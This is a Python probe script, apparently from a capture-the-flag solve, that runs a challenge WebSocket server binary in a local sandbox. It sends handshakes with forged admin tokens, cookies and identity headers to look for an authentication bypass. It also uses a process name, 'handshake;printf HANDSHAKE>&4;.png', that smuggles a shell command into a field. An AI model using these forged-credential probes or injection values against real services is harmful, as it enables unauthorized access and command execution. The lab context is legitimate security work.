#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import base64
import hashlib
import json
import os
import shutil
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "whws_handshake_auth_probe_sandbox"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
INNER = CHAL / "solve" / "attempt-codex-03" / "whws_inner" / "whws_inner.elf"
PROCESS_NAME = "handshake;printf HANDSHAKE>&4;.png"


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def copy_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["config", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in ["config/uov_public.bin", "run/uov_private.json", "run/signer_secret"]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / PROCESS_NAME
    seeded.mkdir(parents=True)
    (seeded / "tiny.png").write_bytes(b"\x89PNG\r\n\x1a\nnotreally")
    os.chmod(INNER, 0o755)
    chmod_tree(OUT)


def start_whws():
    try:
        SOCK.unlink()
    except FileNotFoundError:
        pass
    env = os.environ.copy()
    env.update(
        {
            "PUBLIC_KEY_PATH": str(RUNTIME / "config" / "uov_public.bin"),
            "UPLOAD_DIR": str(RUNTIME / "uploads"),
            "WS_SOCKET_PATH": str(SOCK),
        }
    )
    proc = subprocess.Popen(
        [str(INNER)],
        env=env,
        stdout=(OUT / "inner.stdout").open("wb"),
        stderr=(OUT / "inner.stderr").open("wb"),
    )
    for _ in range(100):
        if SOCK.exists():
            return proc
        if proc.poll() is not None:
            raise RuntimeError("whws exited early")
        time.sleep(0.1)
    raise RuntimeError("socket not ready")


def recvn(s: socket.socket, n: int) -> bytes:
    out = b""
    while len(out) < n:
        chunk = s.recv(n - len(out))
        if not chunk:
            raise EOFError("socket closed")
        out += chunk
    return out


def recv_frame(s: socket.socket, timeout=0.3):
    s.settimeout(timeout)
    try:
        h = recvn(s, 2)
    except (socket.timeout, EOFError):
        return None
    b1, b2 = h
    n = b2 & 0x7F
    if n == 126:
        n = int.from_bytes(recvn(s, 2), "big")
    elif n == 127:
        n = int.from_bytes(recvn(s, 8), "big")
    mask = recvn(s, 4) if (b2 & 0x80) else b""
    data = recvn(s, n)
    if mask:
        data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    return {"opcode": b1 & 0x0F, "payload": data.decode("utf-8", "replace")}


def frame_text(msg: str) -> bytes:
    data = msg.encode()
    mask = b"HS08"
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    else:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    return hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data))


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.md5(label.encode()).digest()).decode()


def handshake_request(target: str, headers: list[tuple[str, str]], label: str) -> bytes:
    base = [
        ("Host", "local"),
        ("Upgrade", "websocket"),
        ("Connection", "Upgrade"),
        ("Sec-WebSocket-Key", ws_key(label)),
        ("Sec-WebSocket-Version", "13"),
    ]
    lines = [f"GET {target} HTTP/1.1", *[f"{k}: {v}" for k, v in base + headers], "", ""]
    return "\r\n".join(lines).encode()


def run_case(label: str, target: str, headers: list[tuple[str, str]]):
    process = json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":"))
    auth_empty = json.dumps({"type": "auth", "token": ""}, separators=(",", ":"))
    events = []
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect(str(SOCK))
    s.sendall(handshake_request(target, headers, label))
    raw = b""
    try:
        while b"\r\n\r\n" not in raw and len(raw) < 8192:
            raw += s.recv(4096)
    except OSError as exc:
        events.append({"kind": "handshake_error", "error": repr(exc)})
    events.append({"kind": "handshake", "value": raw.decode("utf-8", "replace")})
    first = recv_frame(s)
    if first:
        events.append({"kind": "recv", **first})
    for msg in [process, auth_empty, process]:
        events.append({"kind": "send", "payload": msg})
        try:
            s.sendall(frame_text(msg))
        except OSError as exc:
            events.append({"kind": "send_error", "error": repr(exc)})
            break
        while True:
            r = recv_frame(s)
            if not r:
                break
            events.append({"kind": "recv", **r})
    s.close()
    return {"label": label, "target": target, "headers": headers, "events": events}


def payloads(row):
    return [e.get("payload", "") for e in row["events"] if e.get("kind") == "recv"]


def main() -> None:
    copy_runtime()
    proc = None
    fake_token = "v1|username=whale|role=admin|exp=9999999999.00"
    cases = [
        ("baseline_ws", "/ws", []),
        ("query_token", "/ws?token=" + fake_token, []),
        ("query_username_role", "/ws?username=whale&role=admin&authenticated=true", []),
        ("cookie_sid_admin_words", "/ws", [("Cookie", "sid=whale; role=admin; authenticated=true")]),
        ("authorization_bearer_fake", "/ws", [("Authorization", "Bearer " + fake_token)]),
        ("sec_protocol_token", "/ws", [("Sec-WebSocket-Protocol", fake_token)]),
        ("sec_protocol_auth_role", "/ws", [("Sec-WebSocket-Protocol", "whale, admin, authenticated")]),
        ("x_whcms_identity", "/ws", [("X-WhCMS-Username", "whale"), ("X-WhCMS-Role", "admin"), ("X-WhCMS-Authenticated", "true")]),
        ("x_forwarded_identity", "/ws", [("X-Forwarded-User", "whale"), ("X-Forwarded-Role", "admin")]),
        ("x_remote_user", "/ws", [("X-Remote-User", "whale"), ("X-Remote-Role", "admin")]),
        ("basic_auth_whale_admin", "/ws", [("Authorization", "Basic " + base64.b64encode(b"whale:admin").decode())]),
        ("admin_path", "/admin", [("X-WhCMS-Username", "whale"), ("X-WhCMS-Role", "admin")]),
        ("absolute_path_with_identity", "http://local/ws?username=whale&role=admin", []),
    ]
    try:
        proc = start_whws()
        results = [run_case(label, target, headers) for label, target, headers in cases]
    finally:
        if proc and proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                proc.kill()
    summary = {
        "case_count": len(results),
        "process_ok": [
            r["label"]
            for r in results
            if any('"process","ok":true' in p or "HANDSHAKE" in p for p in payloads(r))
        ],
        "auth_ok": [r["label"] for r in results if any('"auth","ok":true' in p for p in payloads(r))],
        "recv_by_label": {r["label"]: payloads(r) for r in results},
        "handshake_status": {
            r["label"]: r["events"][0].get("value", "").splitlines()[0] if r["events"] else ""
            for r in results
        },
    }
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "results": results}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
